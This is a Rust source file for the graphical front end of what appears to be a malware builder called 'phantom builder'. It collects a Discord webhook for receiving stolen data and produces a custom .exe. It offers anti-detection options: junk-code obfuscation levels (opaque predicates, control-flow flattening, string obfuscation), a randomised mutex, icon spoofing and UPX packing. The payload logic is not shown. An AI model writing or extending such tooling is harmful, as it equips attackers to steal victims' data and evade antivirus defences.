use crate::buildjob::{self, Job, Lvl, Msg};
use eframe::egui;
use std::path::PathBuf;
use std::sync::mpsc::{channel, Receiver};

#[derive(PartialEq, Clone, Copy)]
enum Tab {
    Output,
    Options,
}

pub struct App {
    webhook: String,
    fname: String,
    outdir: String,
    junk: u8,
    mutex_rand: bool,
    icon: Option<PathBuf>,
    upx: bool,
    tab: Tab,
    log: Vec<(Lvl, String)>,
    rx: Option<Receiver<Msg>>,
    building: bool,
    modal: Option<(String, String)>,
}

impl App {
    pub fn new(cc: &eframe::CreationContext<'_>) -> Self {
        cc.egui_ctx.set_visuals(egui::Visuals::dark());
        Self {
            webhook: String::new(),
            fname: "phantom.exe".into(),
            outdir: std::env::current_dir()
                .map(|p| p.display().to_string())
                .unwrap_or_default(),
            junk: 1,
            mutex_rand: true,
            icon: None,
            upx: false,
            tab: Tab::Output,
            log: Vec::new(),
            rx: None,
            building: false,
            modal: None,
        }
    }

    fn push(&mut self, l: Lvl, s: String) {
        self.log.push((l, s));
        if self.log.len() > 4000 {
            self.log.drain(..1000);
        }
    }

    fn drain(&mut self) {
        let mut done = false;
        if let Some(rx) = &self.rx {
            while let Ok(m) = rx.try_recv() {
                match m {
                    Msg::Line(l, s) => self.push(l, s),
                    Msg::Done => done = true,
                }
            }
        }
        if done {
            self.rx = None;
            self.building = false;
        }
    }

    fn test_hook(&mut self) {
        let url = self.webhook.trim().to_string();
        if !url.starts_with("https://") {
            self.modal = Some(("Webhook".into(), "URL must start with https://".into()));
            return;
        }
        let (tx, rx) = channel();
        self.rx = Some(rx);
        std::thread::spawn(move || {
            let r = ureq::post(&url)
                .set("Content-Type", "application/json")
                .send_string(r#"{"content":"phantom builder // webhook OK"}"#);
            let m = match r {
                Ok(_) => Msg::Line(Lvl::Ok, "[+] webhook reachable".into()),
                Err(e) => Msg::Line(Lvl::Err, format!("[-] webhook failed: {e}")),
            };
            let _ = tx.send(m);
            let _ = tx.send(Msg::Done);
        });
    }

    fn start_build(&mut self) {
        let webhook = self.webhook.trim().to_string();
        if !webhook.starts_with("https://discord.com/api/webhooks/") {
            self.modal = Some((
                "Webhook".into(),
                "Not a Discord webhook URL. Fix it or build anyway by pressing BUILD again.".into(),
            ));
            if !self.log.iter().any(|(_, s)| s.contains("[!] webhook override")) {
                self.push(Lvl::Warn, "[!] webhook override armed".into());
                return;
            }
        }
        let mut fname = self.fname.trim().to_string();
        if fname.is_empty() {
            fname = "phantom.exe".into();
        }
        if !fname.to_lowercase().ends_with(".exe") {
            fname.push_str(".exe");
        }
        let outdir = PathBuf::from(self.outdir.trim());
        if std::fs::create_dir_all(&outdir).is_err() {
            self.modal = Some(("Output".into(), "Cannot create output directory".into()));
            return;
        }
        if let Some(i) = &self.icon {
            if !crate::junk::valid_ico(i) {
                self.modal = Some(("Icon".into(), "Invalid .ico file".into()));
                return;
            }
        }
        let job = Job {
            webhook,
            fname,
            outdir,
            junk: self.junk,
            mutex_rand: self.mutex_rand,
            icon: self.icon.clone(),
            upx: self.upx,
        };
        let (tx, rx) = channel();
        self.rx = Some(rx);
        self.building = true;
        std::thread::spawn(move || buildjob::run(job, tx));
    }
}

impl eframe::App for App {
    fn update(&mut self, ctx: &egui::Context, _f: &mut eframe::Frame) {
        self.drain();
        if self.building {
            ctx.request_repaint_after(std::time::Duration::from_millis(100));
        }

        if let Some((t, m)) = self.modal.clone() {
            let mut close = false;
            egui::Window::new(t)
                .collapsible(false)
                .resizable(false)
                .anchor(egui::Align2::CENTER_CENTER, [0.0, 0.0])
                .show(ctx, |ui| {
                    ui.label(m);
                    if ui.button("OK").clicked() {
                        close = true;
                    }
                });
            if close {
                self.modal = None;
            }
        }

        egui::TopBottomPanel::top("hook").show(ctx, |ui| {
            ui.horizontal(|ui| {
                ui.label("Discord webhook");
                ui.add(egui::TextEdit::singleline(&mut self.webhook).desired_width(f32::INFINITY));
                if ui.button("Test").clicked() {
                    self.test_hook();
                }
            });
            ui.add_space(4.0);
        });

        egui::TopBottomPanel::top("tabs").show(ctx, |ui| {
            ui.horizontal(|ui| {
                ui.selectable_value(&mut self.tab, Tab::Output, "OUTPUT");
                ui.selectable_value(&mut self.tab, Tab::Options, "OPTIONS");
            });
            ui.separator();
            match self.tab {
                Tab::Output => {
                    egui::Grid::new("g_out").num_columns(2).spacing([10.0, 8.0]).show(ui, |ui| {
                        ui.label("EXE filename");
                        ui.add(egui::TextEdit::singleline(&mut self.fname).desired_width(320.0));
                        ui.end_row();
                        ui.label("Output directory");
                        ui.horizontal(|ui| {
                            ui.add(egui::TextEdit::singleline(&mut self.outdir).desired_width(420.0));
                            if ui.button("Browse").clicked() {
                                if let Some(d) = rfd::FileDialog::new()
                                    .set_directory(&self.outdir)
                                    .pick_folder()
                                {
                                    self.outdir = d.display().to_string();
                                }
                            }
                        });
                        ui.end_row();
                    });
                }
                Tab::Options => {
                    egui::Grid::new("g_opt").num_columns(2).spacing([10.0, 8.0]).show(ui, |ui| {
                        ui.label("Junk code level");
                        ui.horizontal(|ui| {
                            ui.add(egui::Slider::new(&mut self.junk, 0..=3));
                            ui.label(match self.junk {
                                0 => "none",
                                1 => "opaque predicates",
                                2 => "predicates + dead strings",
                                _ => "predicates + strings + CFF + str obf",
                            });
                        });
                        ui.end_row();
                        ui.label("Mutex");
                        ui.checkbox(&mut self.mutex_rand, "randomise name each build");
                        ui.end_row();
                        ui.label("Icon (.ico)");
                        ui.horizontal(|ui| {
                            let txt = self
                                .icon
                                .as_ref()
                                .map(|p| p.display().to_string())
                                .unwrap_or_else(|| "(none)".into());
                            ui.label(txt);
                            if ui.button("Browse").clicked() {
                                if let Some(p) = rfd::FileDialog::new()
                                    .add_filter("icon", &["ico"])
                                    .pick_file()
                                {
                                    if crate::junk::valid_ico(&p) {
                                        self.icon = Some(p);
                                    } else {
                                        self.modal =
                                            Some(("Icon".into(), "Not a valid .ico file".into()));
                                    }
                                }
                            }
                            if self.icon.is_some() && ui.button("Clear").clicked() {
                                self.icon = None;
                            }
                        });
                        ui.end_row();
                        ui.label("Compression");
                        ui.checkbox(&mut self.upx, "UPX --best --lzma");
                        ui.end_row();
                    });
                }
            }
            ui.separator();
        });

        egui::TopBottomPanel::bottom("go").show(ctx, |ui| {
            ui.add_space(4.0);
            let btn = egui::Button::new(egui::RichText::new("BUILD").size(15.0));
            if ui.add_enabled(!self.building, btn).clicked() {
                self.start_build();
            }
            ui.add_space(4.0);
        });

        egui::CentralPanel::default().show(ctx, |ui| {
            ui.label("Build log");
            egui::ScrollArea::vertical()
                .stick_to_bottom(true)
                .auto_shrink([false, false])
                .show(ui, |ui| {
                    for (l, s) in &self.log {
                        let c = match l {
                            Lvl::Ok => egui::Color32::from_rgb(110, 255, 160),
                            Lvl::Err => egui::Color32::from_rgb(255, 105, 105),
                            Lvl::Warn => egui::Color32::from_rgb(255, 200, 100),
                            Lvl::Dim => egui::Color32::from_rgb(140, 140, 140),
                            Lvl::Info => egui::Color32::from_rgb(210, 210, 210),
                        };
                        ui.colored_label(c, egui::RichText::new(s).monospace());
                    }
                });
        });
    }
}